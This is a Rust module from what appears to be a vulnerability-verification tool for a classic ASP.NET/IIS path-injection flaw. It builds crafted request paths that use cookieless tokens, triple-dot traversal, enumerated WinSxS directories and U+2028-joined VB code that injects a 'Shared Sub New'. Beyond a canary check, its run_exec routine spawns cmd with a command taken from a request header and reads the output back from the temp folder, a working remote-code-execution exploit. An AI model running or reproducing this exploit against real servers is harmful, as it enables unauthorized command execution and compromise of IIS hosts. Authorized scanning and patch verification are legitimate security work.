//! 注入验证（PoC）：前置条件 + 注入 `Shared Sub New` 并读取执行证据。
//!
//! 与参考实现同构：正文分两半写标记（`NEMESIIS-R` + `CE:`）+ 主机名，响应头回写
//! 本次运行随机 canary（`X-NemesiIS: <nonce>`）。两者都只有代码真正执行才会出现，
//! URL 回显凑不出这个组合。
//!
//! 前置条件三项（基线 / `(X(A))` token / 三点遍历）先跑；注入按 WinSxS 目录逐个
//! 尝试，命中即停。请求全部经 `raw` 模块原样上送。
use super::raw::{Response, Target, send_raw};
use super::{legacy, plans, split_app_file};
use regex::Regex;
use serde::Serialize;
use std::sync::LazyLock;
use std::time::{Duration, Instant};

pub(crate) const STATUS_NOT_RUN: &str = "NOT_RUN";
pub(crate) const STATUS_CONFIRMED: &str = "INJECTION_CONFIRMED";
pub(crate) const STATUS_SUSPECT: &str = "INJECTION_SUSPECT";
pub(crate) const STATUS_PATCHED: &str = "PATCHED";
pub(crate) const STATUS_BLOCKED: &str = "BLOCKED";
pub(crate) const STATUS_ERROR: &str = "ERROR";
pub(crate) const STATUS_SKIPPED: &str = "SKIPPED";

pub(crate) const EXEC_CONFIRMED: &str = "EXEC_CONFIRMED";
pub(crate) const EXEC_FAILED: &str = "EXEC_FAILED";
pub(crate) const EXEC_BLOCKED: &str = "EXEC_BLOCKED";
pub(crate) const EXEC_ERROR: &str = "EXEC_ERROR";
pub(crate) const EXEC_SKIPPED: &str = "EXEC_SKIPPED";
pub(crate) const END_MARKER: &str = "NEMESIIS-END";

/// 注入代码写回的响应头；值必须等于本次 nonce。
pub(crate) const CANARY_HEADER: &str = "X-NemesiIS";
pub(crate) const DEFAULT_DOTS: usize = 8;

/// 正文回显标记：`NEMESIIS-RCE:<主机名>`。
static MARKER: LazyLock<Regex> =
    LazyLock::new(|| Regex::new("NEMESIIS-RCE:([^\\s<>&\"']{1,63})").unwrap());

/// `aspnet_webadmin/default.aspx` 的 WinSxS 目录名候选表。
///
/// 与仓库根目录的 `nemes-winsxs.txt` 同步（该文件同时供 `init` 写入配置）。
/// 尾部哈希无法离线推导，只能枚举；文件内已按 amd64 优先、现役 Server 优先排序。
pub(crate) static WIN_SXS_DIRS: LazyLock<Vec<String>> = LazyLock::new(|| {
    let mut seen = std::collections::HashSet::new();
    include_str!("../../nemes-winsxs.txt")
        .lines()
        .map(|line| line.split('#').next().unwrap_or_default().trim())
        .filter(|name| !name.is_empty() && seen.insert((*name).to_owned()))
        .map(str::to_owned)
        .collect()
});

#[derive(Debug, Clone, Serialize)]
pub(crate) struct PoCRequest {
    pub method: &'static str,
    pub target: String,
    pub status: u16,
    pub line_len: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub resp_line: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub request_raw: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub response_raw: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
pub(crate) struct Precheck {
    pub baseline: u16,
    #[serde(skip_serializing_if = "is_zero")]
    pub baseline_len: usize,
    pub cookieless: String,
    pub legacy_path: String,
    #[serde(skip_serializing_if = "is_zero")]
    pub request_line_len: usize,
    pub sent_raw_verbatim: bool,
}

fn is_zero(value: &usize) -> bool {
    *value == 0
}

#[derive(Debug, Clone, Serialize)]
pub(crate) struct PoCResult {
    pub status: String,
    pub message: String,
    pub precheck: Precheck,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub requests: Vec<PoCRequest>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub hints: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub waf_hint: Option<String>,
    pub at: String,
    pub duration_ms: u64,
    /// 与项目既有口径一致：注入确认不等于整体修复/利用结论闭环。
    pub exploitation_confirmed: bool,
}

#[derive(Debug, Clone, Serialize)]
pub(crate) struct ExecResult {
    pub status: String,
    pub message: String,
    pub command: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub stdout: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub stderr: String,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub requests: Vec<PoCRequest>,
    pub at: String,
    pub duration_ms: u64,
}

impl ExecResult {
    fn skipped(message: &str, command: &str) -> Self {
        ExecResult {
            status: EXEC_SKIPPED.into(),
            message: message.into(),
            command: command.into(),
            stdout: String::new(),
            stderr: String::new(),
            requests: vec![],
            at: now(),
            duration_ms: 0,
        }
    }
    pub fn label(&self) -> &'static str {
        match self.status.as_str() {
            EXEC_CONFIRMED => "命令执行确认",
            EXEC_BLOCKED => "被拦截",
            EXEC_SKIPPED => "已跳过",
            EXEC_FAILED | EXEC_ERROR => "验证失败",
            _ => "未验证",
        }
    }
}

impl PoCResult {
    fn skipped(message: &str) -> Self {
        PoCResult {
            status: STATUS_SKIPPED.into(),
            message: message.into(),
            precheck: Precheck {
                baseline: 0,
                baseline_len: 0,
                cookieless: legacy::UNKNOWN.into(),
                legacy_path: legacy::UNKNOWN.into(),
                request_line_len: 0,
                sent_raw_verbatim: false,
            },
            requests: vec![],
            hints: vec![],
            waf_hint: None,
            at: now(),
            duration_ms: 0,
            exploitation_confirmed: false,
        }
    }
    pub fn label(&self) -> &'static str {
        match self.status.as_str() {
            STATUS_CONFIRMED => "注入确认",
            STATUS_SUSPECT => "注入疑似",
            STATUS_PATCHED => "未复现",
            STATUS_BLOCKED => "被拦截",
            STATUS_SKIPPED => "已跳过",
            STATUS_ERROR => "验证失败",
            _ => "未验证",
        }
    }
}

fn now() -> String {
    chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

/// canary 长度：8 字节随机小写十六进制。模板预览用等长占位符，保证长度一致。
const NONCE_HEX_LEN: usize = 16;

fn random_nonce() -> String {
    let mut buf = [0u8; 8];
    rand::RngCore::fill_bytes(&mut rand::rngs::OsRng, &mut buf);
    hex::encode(buf)
}

/// 注入技术：通用 WinSxS 落点、已有 VB 页面 + cookieless、已有 VB 页面。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Technique {
    Universal,
    PageCookieless,
    Page,
}

impl Technique {
    pub fn parse(value: &str) -> Option<Self> {
        match value {
            "universal" => Some(Self::Universal),
            "page-cookieless" => Some(Self::PageCookieless),
            "page" => Some(Self::Page),
            _ => None,
        }
    }
    fn colon(self) -> bool {
        self != Self::Page
    }
}

/// 注入载荷类型：check 回显执行证据；spawn/read 分两步执行命令并读回输出。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum PayloadKind {
    Check,
    Spawn,
    Read,
}

/// 每行只允许这些 ASCII 字符原样进入路径；其余按 UTF-8 百分号编码。
fn pct(text: &str) -> String {
    const SAFE: &str = "-._~!$'()*+,;=:@&";
    let mut out = String::with_capacity(text.len() * 2);
    for ch in text.chars() {
        if ch.is_ascii_alphanumeric() || SAFE.contains(ch) {
            out.push(ch);
        } else {
            let mut buf = [0u8; 4];
            for byte in ch.encode_utf8(&mut buf).bytes() {
                out.push_str(&format!("%{byte:02X}"));
            }
        }
    }
    out
}

/// 与参考实现一致：载荷行用 U+2028 连接，引号用可写入文件名中的全角引号。
fn payload_text(kind: PayloadKind, colon: bool, nonce: &str) -> String {
    let lq = '\u{201c}';
    let rq = '\u{201d}';
    let head = format!("{}{rq},1)", if colon { ":" } else { "" });
    let body: Vec<String> = match kind {
        PayloadKind::Check => vec![
            "Dim r=HttpContext.Current.Response".into(),
            format!("r.Write({lq}NEMESIIS-R{rq} & {lq}CE:{rq} & System.Environment.MachineName)"),
            format!("r.Headers({lq}{CANARY_HEADER}{rq})={lq}{nonce}{rq}:r.Flush:r.End"),
        ],
        PayloadKind::Spawn => vec![format!(
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo({lq}cmd{rq},HttpContext.Current.Request.Headers({lq}X-C{rq}))With{{.UseShellExecute=False}}).WaitForExit()"
        )],
        PayloadKind::Read => vec![
            "Dim r=HttpContext.Current.Response".into(),
            "Dim t=System.IO.Path.GetTempPath".into(),
            format!("r.WriteFile(t & {lq}o{rq})"),
            format!("r.WriteFile(t & {lq}e{rq})"),
            "r.End".into(),
        ],
    };
    let mut lines = vec![
        head,
        "#If P=0".into(),
        "End Sub".into(),
        "Shared Sub New".into(),
    ];
    lines.extend(body);
    lines.extend([
        "End Sub".into(),
        "Sub R(__ctrl)".into(),
        "#Const P=1".into(),
        "#EndIf".into(),
    ]);
    lines.join("\u{2028}")
}

fn payload_segment(kind: PayloadKind, colon: bool, nonce: &str) -> String {
    format!("{}\u{2028}'{nonce}", payload_text(kind, colon, nonce))
}

fn page_relative<'a>(app_path: &str, page: &'a str) -> &'a str {
    page.trim_start_matches(app_path).trim_start_matches('/')
}

/// 构造一条注入路径；`max_segment` 按参考实现检查解码后的段长度。
pub(crate) fn build_injection_path(
    technique: Technique,
    app_path: &str,
    page: &str,
    winsxs_dir: &str,
    kind: PayloadKind,
    nonce: &str,
    dots: usize,
    max_segment: usize,
) -> anyhow::Result<String> {
    let decoded = payload_segment(kind, technique.colon(), nonce);
    let limit = if max_segment == 0 { 260 } else { max_segment };
    // page 技术会把伪造目录段补到 250 字符；参考实现校验的是补足后的段长度。
    let decoded_len = decoded.chars().count();
    let segment_len = if technique == Technique::Page {
        decoded_len.max(250)
    } else {
        decoded_len
    };
    anyhow::ensure!(
        segment_len <= limit,
        "注入段 {segment_len} 字符，超过 max-segment {limit}；缩短页面/载荷或调大目标注册表值"
    );
    let segment = pct(&decoded);
    match technique {
        Technique::Universal => {
            let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
            // 目录名或完整的相对页面路径（参考实现 --page-path）。
            let target_rel = if winsxs_dir.contains('/') {
                winsxs_dir.trim_start_matches('/').to_owned()
            } else {
                format!("Windows/WinSxS/{winsxs_dir}/default.aspx")
            };
            let components = target_rel
                .split('/')
                .filter(|part| !part.is_empty())
                .count();
            let depth = 1 + dots + components + 1;
            Ok(format!(
                "{app_path}(X(A))/{segment}{traverse}/{target_rel}/{pad}/..?{back}?x",
                traverse = "/...".repeat(dots),
                pad = "s".repeat(42),
                back = "\\..".repeat(depth),
            ))
        }
        Technique::PageCookieless => {
            let relative = page_relative(app_path, page);
            let parts = relative.split('/').filter(|part| !part.is_empty()).count();
            let depth = 1 + 1 + parts + 1;
            Ok(format!(
                "{app_path}(X(A))/{segment}/.../{relative}/{pad}/..?{back}?x",
                pad = "s".repeat(42),
                back = "\\..".repeat(depth),
            ))
        }
        Technique::Page => {
            let relative = page_relative(app_path, page);
            let padding = 250usize.saturating_sub(decoded.chars().count());
            Ok(format!(
                "{}/{}{segment}/..%20/{relative}",
                app_path.trim_end_matches('/'),
                "A".repeat(padding)
            ))
        }
    }
}

/// 兼容旧调用：universal + check 载荷。
fn executable_injection(app_path: &str, nonce: &str, winsxs_dir: &str, dots: usize) -> String {
    build_injection_path(
        Technique::Universal,
        app_path,
        "/",
        winsxs_dir,
        PayloadKind::Check,
        nonce,
        dots,
        0,
    )
    .unwrap_or_else(|error| format!("/invalid-injection:{error}"))
}

/// 把 WinSxS 目录名压缩成 `x86 4.0.15920.100` 便于展示。
pub(crate) fn short_winsxs(dir: &str) -> String {
    let name = if dir.contains('/') {
        dir.trim_end_matches('/').rsplit('/').nth(1).unwrap_or(dir)
    } else {
        dir
    };
    let mut parts = name.split('_');
    let arch = parts.next().unwrap_or(name);
    for part in parts {
        if part.starts_with("4.0.") || part.starts_with("10.0.") || part.starts_with("6.3.") {
            return format!("{arch} {part}");
        }
    }
    name.to_owned()
}

fn status_rank(status: &str) -> u8 {
    match status {
        STATUS_CONFIRMED => 4,
        STATUS_SUSPECT => 3,
        STATUS_BLOCKED => 2,
        STATUS_PATCHED => 1,
        _ => 0,
    }
}

/// 单个注入响应的结论。canary 为本次运行的随机串。
pub(crate) fn classify_injection(response: &Response, canary: &str) -> (String, String) {
    let body = String::from_utf8_lossy(&response.body).into_owned();
    let low_body = body.to_ascii_lowercase();
    let low_header = response.header_raw.to_ascii_lowercase();
    let blocked = matches!(response.status, 403 | 406 | 429 | 501)
        || low_body.contains("request rejected")
        || low_body.contains("access denied")
        || low_body.contains("modsecurity")
        || low_header.contains("mod_security");
    if blocked {
        return (
            STATUS_BLOCKED.into(),
            format!(
                "请求被拦截层拒绝（HTTP {}），无法判定漏洞状态",
                response.status
            ),
        );
    }
    if !canary.is_empty()
        && response
            .header(CANARY_HEADER)
            .is_some_and(|value| value.trim() == canary)
    {
        return (
            STATUS_CONFIRMED.into(),
            format!(
                "注入的 Shared Sub New 已执行：响应头 {CANARY_HEADER} 回显 canary {canary}（HTTP {}，注入行 {} 字节）",
                response.status, response.request_line_len
            ),
        );
    }
    if let Some(found) = MARKER.find(&body) {
        return (
            STATUS_CONFIRMED.into(),
            format!(
                "注入的 Shared Sub New 已执行：回显 {}（HTTP {}，注入行 {} 字节）",
                found.as_str(),
                response.status,
                response.request_line_len
            ),
        );
    }
    if response.status == 500 {
        let compile = low_body.contains("compiler error")
            || low_body.contains("compilermessage")
            || low_body.contains("bc30")
            || low_body.contains("vbc")
            || low_body.contains("temporary asp.net files");
        return (
            STATUS_SUSPECT.into(),
            if compile {
                "返回 ASP.NET 编译错误（HTTP 500），未回显执行标记，需人工复核".to_owned()
            } else {
                "返回 HTTP 500，但未回显执行标记，可能被 customErrors 遮蔽，需人工复核".into()
            },
        );
    }
    if matches!(response.status, 400 | 404 | 405) {
        return (
            STATUS_PATCHED.into(),
            format!(
                "特制路径未被编译管线接受（HTTP {}），未复现注入",
                response.status
            ),
        );
    }
    (
        STATUS_PATCHED.into(),
        format!(
            "响应与基线一致（HTTP {}），未观察到执行效果",
            response.status
        ),
    )
}

fn precheck_hints(out: &PoCResult) -> Vec<String> {
    let mut hints = Vec::new();
    match out.precheck.cookieless.as_str() {
        legacy::NOT_IN_EFFECT => hints.push(
            "cookieless 未生效：aspnet_filter.dll 可能未加载，或前置层已改写 (X(A)) token".into(),
        ),
        legacy::BLOCKED => {
            hints.push("中间设备拦截了 (X(A)) token：WAF/反向代理可能在归一化或丢弃该片段".into())
        }
        _ => {}
    }
    match out.precheck.legacy_path.as_str() {
        legacy::REJECTED => hints.push(
            "三点遍历被拒：应用可能 targetFramework ≥ 4.6.2，或 Switch.System.IO.UseLegacyPathHandling=false，或已装 2026-12-08 补丁"
                .into(),
        ),
        legacy::BLOCKED => {
            hints.push("中间设备拦截了 ... 遍历：检查 WAF 对连续点号的规则".into())
        }
        _ => {}
    }
    match out.status.as_str() {
        STATUS_PATCHED => hints.extend([
            "确认目标是否已安装 2026-12-08 .NET Framework 累积更新（装完需重启）".to_owned(),
            format!(
                "WinSxS 下 aspnet_webadmin 目录名/版本可能不在内置 {} 个候选内，可用覆盖目录名指定目标机实际目录",
                WIN_SXS_DIRS.len()
            ),
            "确认请求是否被中间层改写了 ? 或反斜杠（本工具已用原始 socket，请核对抓包）".to_owned(),
            "确认目标不是 ASP.NET Core / .NET 5+（不受影响）".to_owned(),
        ]),
        STATUS_BLOCKED => hints.extend([
            "WAF 可能阻断了 %E2%80%A8 / %E2%80%9D / ... 组合：查 WAF 日志确认命中哪条规则".to_owned(),
            "若确需验证，请在自有测试环境绕过 WAF 直连 IIS 复测".to_owned(),
        ]),
        STATUS_SUSPECT => hints.extend([
            "未回显执行标记：可能错误页被定制、或注入点被部分转义，需人工看响应正文与 IIS 日志"
                .to_owned(),
            "若仅返回通用 500：目标可能启用了 customErrors（默认 RemoteOnly），远程看不到错误详情；可在服务器侧临时关闭 customErrors 或查事件日志/IIS 日志确认"
                .to_owned(),
        ]),
        _ => {}
    }
    hints
}

/// 运行参数。默认值全部来自参考实现的默认值。
#[derive(Debug, Clone)]
pub(crate) struct PocOptions {
    /// 覆盖前置探测使用的页面路径。
    pub page: Option<String>,
    /// 注入路径的 `...` 穿越段数量。
    pub dots: usize,
    /// 覆盖 WinSxS 目录名候选。
    pub winsxs: Vec<String>,
    /// 覆盖 Host 头。
    pub host_header: Option<String>,
    /// 逐次授权确认；缺省即跳过。
    pub ack: bool,
    /// 注入技术（参考实现 `--technique`）。
    pub technique: Technique,
    /// http.sys UrlSegmentMaxLength；注入段超过该值会被目标提前拒绝。
    pub max_segment: usize,
    /// 第一个候选失败后不再尝试其余目录（参考实现 `--stop-on-first`）。
    pub stop_on_first: bool,
    /// 固定 nonce，便于复现（参考实现 `--nonce`）。
    pub nonce: Option<String>,
    /// exec 读回输出的重试次数与间隔。
    pub read_retries: usize,
    pub read_delay_ms: u64,
}

impl Default for PocOptions {
    fn default() -> Self {
        PocOptions {
            page: None,
            dots: DEFAULT_DOTS,
            winsxs: vec![],
            host_header: None,
            ack: false,
            technique: Technique::Universal,
            max_segment: 260,
            stop_on_first: false,
            nonce: None,
            read_retries: 3,
            read_delay_ms: 500,
        }
    }
}

/// 对已完成指纹识别的目标执行前置条件 + 注入探测。
pub(crate) async fn run_poc(
    target: &Target,
    page: &str,
    eligible: bool,
    impact_level: &str,
    options: &PocOptions,
) -> PoCResult {
    let started = Instant::now();
    if !options.ack {
        return PoCResult::skipped("未确认授权（需要 --nemes-poc-ack 或页面勾选授权），已跳过");
    }
    if !eligible {
        return PoCResult::skipped("非 IIS + 经典 ASP.NET，无需验证");
    }
    if impact_level == super::LEVEL_NOT_AFFECTED {
        return PoCResult::skipped("版本指纹显示已修复或不在影响面内");
    }

    let page = options.page.clone().unwrap_or_else(|| page.to_owned());
    let page = super::sanitized_page(&page);
    let nonce = options
        .nonce
        .as_deref()
        .map(|value| {
            value
                .chars()
                .filter(|ch| ch.is_ascii_alphanumeric())
                .take(64)
                .collect::<String>()
        })
        .filter(|value| !value.is_empty())
        .unwrap_or_else(random_nonce);
    let dots = if options.dots == 0 {
        DEFAULT_DOTS
    } else {
        options.dots
    };
    let path_plans = plans(&page);
    let (app_path, _) = split_app_file(&page);
    let dirs: Vec<String> = if options.winsxs.is_empty() {
        WIN_SXS_DIRS.clone()
    } else {
        options.winsxs.clone()
    };
    let host_header = options.host_header.as_deref();
    let mut out = PoCResult {
        status: STATUS_NOT_RUN.into(),
        message: String::new(),
        precheck: Precheck {
            baseline: 0,
            baseline_len: 0,
            cookieless: legacy::UNKNOWN.into(),
            legacy_path: legacy::UNKNOWN.into(),
            request_line_len: 0,
            sent_raw_verbatim: true,
        },
        requests: vec![],
        hints: vec![],
        waf_hint: None,
        at: now(),
        duration_ms: 0,
        exploitation_confirmed: false,
    };

    // 1) 基线
    let base = match send_raw(target, &path_plans.baseline, &[], host_header).await {
        Ok(response) => {
            out.requests
                .push(request_row(&path_plans.baseline, "基线", &response));
            response
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.baseline, "基线", &error));
            out.status = STATUS_ERROR.into();
            out.message = format!("基线请求失败: {error}");
            out.duration_ms = started.elapsed().as_millis() as u64;
            out.hints = precheck_hints(&out);
            return out;
        }
    };
    out.precheck.baseline = base.status;
    out.precheck.baseline_len = base.body.len();

    // 2) (X(A)) token
    let cookieless_status = match send_raw(target, &path_plans.cookieless, &[], host_header).await {
        Ok(response) => {
            out.requests.push(request_row(
                &path_plans.cookieless,
                "(X(A)) token",
                &response,
            ));
            response.status
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.cookieless, "(X(A)) token", &error));
            0
        }
    };
    // 3) 三点遍历
    let legacy_status = match send_raw(target, &path_plans.legacy, &[], host_header).await {
        Ok(response) => {
            out.requests
                .push(request_row(&path_plans.legacy, "三点遍历", &response));
            response.status
        }
        Err(error) => {
            out.requests
                .push(failed_row(&path_plans.legacy, "三点遍历", &error));
            0
        }
    };
    let (cookieless_state, legacy_state) =
        super::classify_precheck(base.status, cookieless_status, legacy_status);
    out.precheck.cookieless = cookieless_state.to_owned();
    out.precheck.legacy_path = legacy_state.to_owned();

    // 4) 注入：按 WinSxS 目录逐个尝试，命中即停。
    let mut best = (STATUS_ERROR.to_owned(), String::new(), 0usize);
    let mut last_error: Option<String> = None;
    for dir in &dirs {
        let injection = match build_injection_path(
            options.technique,
            &app_path,
            &page,
            dir,
            PayloadKind::Check,
            &nonce,
            dots,
            options.max_segment,
        ) {
            Ok(path) => path,
            Err(error) => {
                best = (STATUS_ERROR.into(), error.to_string(), 0);
                break;
            }
        };
        let note = format!("注入探测 {}", short_winsxs(dir));
        let response = match send_raw(target, &injection, &[], host_header).await {
            Ok(response) => {
                out.requests.push(request_row(&injection, &note, &response));
                response
            }
            Err(error) => {
                let text = error.to_string();
                let retryable = ["reset", "timeout", "broken pipe", "EOF"]
                    .iter()
                    .any(|needle| text.contains(needle));
                if !retryable {
                    out.requests.push(failed_row(&injection, &note, &error));
                    last_error = Some(text);
                    continue;
                }
                tokio::time::sleep(Duration::from_millis(800)).await;
                match send_raw(target, &injection, &[], host_header).await {
                    Ok(response) => {
                        out.requests.push(request_row(
                            &injection,
                            &format!("{note}（重试）"),
                            &response,
                        ));
                        response
                    }
                    Err(error) => {
                        out.requests.push(failed_row(&injection, &note, &error));
                        last_error = Some(error.to_string());
                        continue;
                    }
                }
            }
        };
        let (status, message) = classify_injection(&response, &nonce);
        let rank = status_rank(&status);
        if rank > status_rank(&best.0) {
            best = (status.clone(), message, response.request_line_len);
        }
        if status == STATUS_CONFIRMED {
            break;
        }
        if options.stop_on_first {
            break;
        }
    }
    out.duration_ms = started.elapsed().as_millis() as u64;
    out.precheck.request_line_len = best.2;
    out.status = if best.1.is_empty() {
        STATUS_ERROR.into()
    } else {
        best.0
    };
    out.message = if best.1.is_empty() {
        last_error.map_or_else(
            || "注入探测请求失败（上下文已取消）".into(),
            |error| format!("注入探测请求失败: {error}"),
        )
    } else {
        best.1
    };
    out.exploitation_confirmed = out.status == STATUS_CONFIRMED;
    if out.status == STATUS_BLOCKED {
        out.waf_hint = Some("疑似 WAF / 反向代理拦截，见 hints".into());
    }
    out.hints = precheck_hints(&out);
    out
}

/// 解码命令输出：优先 UTF-8，其次 Windows 中文/西文代码页。
fn decode_console(bytes: &[u8]) -> String {
    if let Ok(text) = std::str::from_utf8(bytes) {
        return text.to_owned();
    }
    let (text, _, _) = encoding_rs::GBK.decode(bytes);
    text.into_owned()
}

/// 执行命令验证：spawn 启动 cmd，read 读回 `%TEMP%\\o` 与 `%TEMP%\\e`。
/// 只有读回结束标记才算真正执行成功；其它情况保留请求明细供排查。
pub(crate) async fn run_exec(
    target: &Target,
    page: &str,
    eligible: bool,
    impact_level: &str,
    options: &PocOptions,
    command: &str,
) -> ExecResult {
    let started = Instant::now();
    let command = command.trim();
    if !options.ack {
        return ExecResult::skipped("未确认授权（需要 --nemes-exec-ack）", command);
    }
    if !eligible {
        return ExecResult::skipped("非 IIS + 经典 ASP.NET，无需执行命令", command);
    }
    if impact_level == super::LEVEL_NOT_AFFECTED {
        return ExecResult::skipped("版本指纹显示已修复或不在影响面内", command);
    }
    if command.is_empty() {
        return ExecResult::skipped("缺少要执行的命令", command);
    }
    let page = options.page.clone().unwrap_or_else(|| page.to_owned());
    let page = super::sanitized_page(&page);
    let (app_path, _) = split_app_file(&page);
    let dirs: Vec<String> = if options.winsxs.is_empty() {
        WIN_SXS_DIRS.clone()
    } else {
        options.winsxs.clone()
    };
    let host_header = options.host_header.as_deref();
    let cmdline = format!("/c ({command}) > %TEMP%\\o 2> %TEMP%\\e & echo {END_MARKER}>>%TEMP%\\o");
    let mut out = ExecResult {
        status: EXEC_ERROR.into(),
        message: String::new(),
        command: command.into(),
        stdout: String::new(),
        stderr: String::new(),
        requests: vec![],
        at: now(),
        duration_ms: 0,
    };
    let read_retries = options.read_retries.clamp(1, 10);
    let read_delay = Duration::from_millis(options.read_delay_ms.min(5_000));
    let mut viable = 0usize;
    let mut blocked = false;
    let mut last_status = 0u16;
    let mut last_error: Option<String> = None;

    for dir in &dirs {
        let spawn_path = match build_injection_path(
            options.technique,
            &app_path,
            &page,
            dir,
            PayloadKind::Spawn,
            &random_nonce(),
            options.dots,
            options.max_segment,
        ) {
            Ok(path) => path,
            Err(error) => {
                out.status = EXEC_ERROR.into();
                out.message = error.to_string();
                out.duration_ms = started.elapsed().as_millis() as u64;
                return out;
            }
        };
        let note = format!("命令启动 {}", short_winsxs(dir));
        let spawn = match send_raw(
            target,
            &spawn_path,
            &[("X-C".to_owned(), cmdline.clone())],
            host_header,
        )
        .await
        {
            Ok(response) => {
                out.requests
                    .push(request_row(&spawn_path, &note, &response));
                response
            }
            Err(error) => {
                out.requests.push(failed_row(&spawn_path, &note, &error));
                last_error = Some(error.to_string());
                if options.stop_on_first {
                    break;
                }
                continue;
            }
        };
        last_status = spawn.status;
        if matches!(spawn.status, 403 | 406 | 429 | 501) {
            blocked = true;
        }
        if !matches!(spawn.status, 200 | 500) {
            if options.stop_on_first {
                break;
            }
            continue;
        }
        viable += 1;
        for attempt in 0..read_retries {
            let read_path = match build_injection_path(
                options.technique,
                &app_path,
                &page,
                dir,
                PayloadKind::Read,
                &random_nonce(),
                options.dots,
                options.max_segment,
            ) {
                Ok(path) => path,
                Err(error) => {
                    out.status = EXEC_ERROR.into();
                    out.message = error.to_string();
                    out.duration_ms = started.elapsed().as_millis() as u64;
                    return out;
                }
            };
            let read = match send_raw(target, &read_path, &[], host_header).await {
                Ok(response) => {
                    out.requests.push(request_row(
                        &read_path,
                        &format!("读取输出（第 {} 次）", attempt + 1),
                        &response,
                    ));
                    response
                }
                Err(error) => {
                    out.requests
                        .push(failed_row(&read_path, "读取输出", &error));
                    last_error = Some(error.to_string());
                    break;
                }
            };
            let text = decode_console(&read.body);
            if let Some(index) = text.find(END_MARKER) {
                out.status = EXEC_CONFIRMED.into();
                out.stdout = text[..index].trim_end_matches(['\r', '\n']).to_owned();
                out.stderr = text[index + END_MARKER.len()..]
                    .trim_matches(['\r', '\n'])
                    .to_owned();
                out.message = format!(
                    "命令已在目标上执行，读回 {} 字节输出（spawn HTTP {}）",
                    out.stdout.len(),
                    spawn.status
                );
                out.duration_ms = started.elapsed().as_millis() as u64;
                return out;
            }
            if read.status != 200 {
                break;
            }
            if attempt + 1 < read_retries {
                tokio::time::sleep(read_delay).await;
            }
        }
        if options.stop_on_first {
            break;
        }
    }

    out.duration_ms = started.elapsed().as_millis() as u64;
    out.status = if blocked && viable == 0 {
        EXEC_BLOCKED.into()
    } else if viable > 0 {
        EXEC_FAILED.into()
    } else {
        EXEC_ERROR.into()
    };
    out.message = if viable > 0 {
        format!(
            "命令已启动，但没读回输出（spawn HTTP {last_status}）；可能 %TEMP% 不可写、应用池正在重启或 EDR 拦截了命令行"
        )
    } else if let Some(error) = last_error {
        format!("命令启动请求失败: {error}")
    } else {
        format!("没有候选落点进入编译管线（最后一个状态 HTTP {last_status}）")
    };
    out
}

fn request_row(target_path: &str, note: &str, response: &Response) -> PoCRequest {
    PoCRequest {
        method: "GET",
        target: target_path.to_owned(),
        status: response.status,
        line_len: response.request_line_len,
        note: Some(note.to_owned()),
        resp_line: Some(response.status_line.clone()),
        request_raw: Some(response.request_raw.clone()),
        response_raw: Some(response.response_raw.clone()),
    }
}

/// 只打印注入请求模板（Host 用占位符），不发包。对应参考实现 `-raw-dump`。
pub fn template_dump(host: &str, page: &str, dots: usize, winsxs: &[String]) -> String {
    let page = super::sanitized_page(page);
    let (app_path, _) = split_app_file(&page);
    let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
    let dirs: Vec<String> = if winsxs.is_empty() {
        WIN_SXS_DIRS.clone()
    } else {
        winsxs.to_vec()
    };
    let host = if host.is_empty() { "TARGET-HOST" } else { host };
    let mut out = String::new();
    out.push_str("GET ");
    out.push_str(&executable_injection(
        &app_path,
        &"0".repeat(NONCE_HEX_LEN),
        &dirs[0],
        dots,
    ));
    out.push_str(" HTTP/1.1\r\n");
    out.push_str(&format!("Host: {host}\r\n"));
    out.push_str("User-Agent: x2shell-check\r\n");
    out.push_str("Accept: */*\r\nAccept-Encoding: identity\r\nCache-Control: no-cache\r\nConnection: close\r\n\r\n");
    out
}

/// 供界面与命令行展示的模板摘要：页面、穿越段数、候选目录数与首条请求行样例。
pub fn template_summary(
    host: &str,
    page: &str,
    dots: usize,
    winsxs: &[String],
) -> serde_json::Value {
    let page = super::sanitized_page(page);
    let (app_path, _) = split_app_file(&page);
    let dots = if dots == 0 { DEFAULT_DOTS } else { dots };
    let total = if winsxs.is_empty() {
        WIN_SXS_DIRS.len()
    } else {
        winsxs.len()
    };
    let first = winsxs
        .first()
        .cloned()
        .unwrap_or_else(|| WIN_SXS_DIRS[0].clone());
    let line = executable_injection(&app_path, &"0".repeat(NONCE_HEX_LEN), &first, dots);
    serde_json::json!({
        "page": page,
        "dots": dots,
        "winsxs_total": total,
        "host": if host.is_empty() { "TARGET-HOST" } else { host },
        "request_line": line,
        "request_line_len": line.len(),
        "canary_header": CANARY_HEADER,
    })
}

fn failed_row(target_path: &str, note: &str, error: &anyhow::Error) -> PoCRequest {
    PoCRequest {
        method: "GET",
        target: target_path.to_owned(),
        status: 0,
        line_len: target_path.len(),
        note: Some(format!("{note}（失败: {error}）")),
        resp_line: None,
        request_raw: None,
        response_raw: None,
    }
}

/// 服务器侧版本核对：解析 `host<TAB>版本` 行并折算影响。
pub(crate) fn parse_version_lines(text: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let (host, payload) = match line.split_once('\t') {
            Some((host, payload)) => (host.to_owned(), payload.to_owned()),
            None => {
                let mut fields = line.split_whitespace();
                let Some(host) = fields.next() else {
                    continue;
                };
                let payload = fields.collect::<Vec<_>>().join(" ");
                (host.to_owned(), payload)
            }
        };
        let host = normalize_host(&host);
